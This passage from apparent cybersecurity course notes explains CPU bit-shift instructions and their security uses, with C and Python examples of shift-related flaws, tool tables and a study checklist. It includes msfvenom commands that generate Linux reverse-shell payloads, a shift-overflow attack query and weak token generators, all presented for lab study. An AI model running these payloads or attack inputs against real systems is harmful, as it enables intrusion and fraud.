    uint32_t total = count << element_size_bits;
    printf("count=%u, shift=%u, total=%u\n", count, element_size_bits, total);
    printf("Overflow! count×16 = %llu but stored as %u\n",
           (unsigned long long)count * 16, total);

    return 0;
}
EOF

gcc -g -fsanitize=undefined -o shift_vuln shift_vuln.c
./shift_vuln
# UBSan will catch the undefined shift behavior!
```

---

## 15. Metasploitable2 Correlation

### Shifts in Metasploit Exploit Internals

#### 15.1 Examining Encoded Payloads for Shift Patterns

```bash
# Generate a payload and examine for shift-based encoding
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<your_ip> LPORT=4444 \
         -f raw -o payload.bin

# Check entropy (high = encoded/shifted)
python3 -c "
import sys, math, collections

with open('payload.bin', 'rb') as f:
    data = f.read()

freq = collections.Counter(data)
total = len(data)
entropy = -sum((c/total) * math.log2(c/total) for c in freq.values())
print(f'File: payload.bin ({total} bytes)')
print(f'Shannon entropy: {entropy:.2f} bits/byte')
print(f'Max possible: 8.00 bits/byte')
print(f'Assessment: {\"likely encoded\" if entropy > 6.5 else \"likely plaintext\"}')
"

# Disassemble raw payload to see shift instructions:
ndisasm -b 32 payload.bin | head -30
```

#### 15.2 Buffer Overflow + Shellcode with Shift Decoder

```bash
# On Metasploitable2, services may have stack overflows
# Shellcode often uses shift-based decoders

# From Kali, examine shellcode patterns:
msfvenom -p linux/x86/exec CMD=id -e x86/alpha_mixed -f raw | xxd | head

# See the decoder stub (often uses shifts/rotates to decode the rest)
msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.1.1 LPORT=4444 \
         -e x86/shikata_ga_nai -f c
# Shikata ga nai = XOR + additive feedback; uses shifts in feedback computation
```

---

## 16. Web Application Parallels

### Shifts in Web Security

#### 16.1 Bit-Shifting in Token Generation (Weak PRNG)

```python
# VULNERABLE: LCG PRNG using only shifts — predictable!
class WeakRandom:
    def __init__(self, seed):
        self.state = seed

    def next(self):
        # Simple LFSR using shifts (Linear Feedback Shift Register)
        self.state = (self.state >> 1) ^ (-(self.state & 1) & 0xB400)
        return self.state

# If session tokens are generated this way:
rng = WeakRandom(12345)
token1 = rng.next()
token2 = rng.next()
# Attacker can predict all future tokens from one observed token!

# SECURE: Use os.urandom() or secrets module
import secrets
token = secrets.token_hex(32)
```

#### 16.2 Shift-Based Hash in URL Shorteners (Predictable IDs)

```python
# WEAK: using shift operations to generate "unique" short IDs
def weak_id(sequential_num):
    return (sequential_num << 4) ^ (sequential_num >> 2)  # trivially reversible!

# Attacker can enumerate all IDs and access others' content
# e.g., URL shortener with predictable IDs

# SECURE: Use cryptographic random, not shift-based
import secrets
def secure_id():
    return secrets.token_urlsafe(8)
```

#### 16.3 Integer Overflow via Shift in Discount Calculation

```python
# VULNERABLE:
def apply_discount(price, discount_shift):
    # discount_shift = number of bit-positions to shift price right (divide by 2^n)
    discounted = price >> discount_shift   # if discount_shift is huge → price = 0
    return max(0, discounted)

# Attack: discount_shift = 64 → price >> 64 = 0 in most languages → free item!
# Test: ?price=999&discount_shift=64
```

---

## 17. Tools Reference

| Tool         | Command                                                            | Use for Shifts                                      |
| ------------ | ------------------------------------------------------------------ | --------------------------------------------------- |
| `gcc -S`     | `gcc -S -O0 file.c`                                                | See how C shifts compile to assembly                |
| `objdump`    | `objdump -d binary \| grep -E "shl\|shr\|sar\|rol\|ror\|rcl\|rcr"` | Find shift instructions in binaries                 |
| `gdb`        | `stepi` + `info registers eflags`                                  | Watch CF change after each shift                    |
| `ndisasm`    | `ndisasm -b 32 shellcode.bin`                                      | Disassemble raw shellcode                           |
| `binwalk -E` | `binwalk -E file.bin`                                              | Entropy analysis (detect shift-obfuscated sections) |
| `radare2`    | `r2 binary` → `/ad shl`                                            | Find all shift instructions                         |
| `pwntools`   | Python                                                             | `p32()`, bit ops for exploit building               |
| `msfvenom`   | `msfvenom -e x86/shikata_ga_nai`                                   | See shift-based encoding in payloads                |
| `UBSan`      | `gcc -fsanitize=undefined`                                         | Detect undefined shift behavior                     |

### Quick GDB Commands for Shift Analysis

```bash
gdb ./binary
(gdb) break main
(gdb) run
(gdb) stepi           # step one instruction
(gdb) info registers  # all registers
(gdb) print ($eflags >> 0) & 1   # CF (carry — set by shifts)
(gdb) print ($eflags >> 7) & 1   # SF (sign — set by SAR)
(gdb) print ($eflags >> 6) & 1   # ZF (zero — set if result=0)
(gdb) x/20i $eip      # show next 20 instructions
```

---

## 18. Quick Reference Summary

### All Shift Instructions

```
SHL / LSL  | Left  | 0 fills LSB | MSB→CF   | Bits lost | ×2ⁿ (unsigned)
SHR / LSR  | Right | 0 fills MSB | LSB→CF   | Bits lost | ÷2ⁿ (unsigned)
SAR / ASR  | Right | Sign fills  | LSB→CF   | Bits lost | ÷2ⁿ (signed, sign preserved)
SAL / ASL  | Left  | 0 fills LSB | MSB→CF   | Bits lost | Same as SHL!
ROL        | Left  | MSB wraps→LSB | MSB→CF | None      | Cyclic rotation
ROR        | Right | LSB wraps→MSB | LSB→CF | None      | Cyclic rotation
RCL        | Left  | CF wraps→LSB  | MSB→CF | None      | 9/33/65-bit rotation
RCR        | Right | CF wraps→MSB  | LSB→CF | None      | 9/33/65-bit rotation
```

### Key Rules

```
1. SAL == SHL  (identical instructions — only one needed)
2. SAR ≠ SHR  (SAR sign-extends, SHR zero-fills — critical for signed numbers!)
3. SHL n  = multiply by 2ⁿ  (fast, compiler uses this automatically)
4. SHR n  = divide by 2ⁿ   (unsigned only!)
5. SAR n  = divide by 2ⁿ   (signed, preserves sign)
6. ROL/ROR = no bits lost   (used in crypto for mixing)
7. RCL/RCR = CF acts as extra bit (bridges multi-word rotations)
8. Shift by ≥ register width = UNDEFINED BEHAVIOR in C!
```

### Security Cheat Sheet

```
Shift Concept              → Security Vulnerability / Application
──────────────────────────────────────────────────────────────────
SHL without bounds check   → Integer overflow (×2ⁿ can overflow)
SHR/SAR confusion          → Signed/unsigned logic bugs
Shift by user-controlled n → Undefined behavior if n ≥ 32/64
ROL/ROR in crypto          → Core of SHA-256, MD5, ChaCha20
ROL byte-by-byte loop      → String obfuscation in malware
ROR-13 hash                → API resolution in shellcode
RCL/RCR for multi-word     → Arbitrary-precision crypto arithmetic
High-entropy section       → ROL/XOR obfuscated payload
Variable shift timing      → Timing side channel on secret key bits
```

---

## Further Study Path

### Next Architecture Topics

- [ ] Full Instruction Cycle (Fetch-Decode-Execute with micro-operations)
- [ ] Addressing Modes (how operands are specified — immediate, direct, indirect)
- [ ] Memory Organization and Hierarchy
- [ ] ALU design and datapath
- [ ] Input/Output organization and interrupts (in depth)

### Security Topics to Practice

- [ ] Implement SHA-256 from scratch using only shifts, XOR, and ADD
- [ ] Write a LFSR-based PRNG and demonstrate its predictability
- [ ] Find ROL/ROR patterns in real malware samples (MalwareBazaar)
- [ ] Complete CryptoHack's "Introduction to CryptoHack" (XOR + shifts)
- [ ] Read: "Hacking: The Art of Exploitation" Ch. 2 — bit-level operations
- [ ] Try CTF challenges tagged "bit manipulation" on picoCTF or HackTheBox

---

_Notes compiled for Cybersecurity Department | Computer Architecture Course_
_All practical exercises are to be conducted only on owned systems or authorized environments_
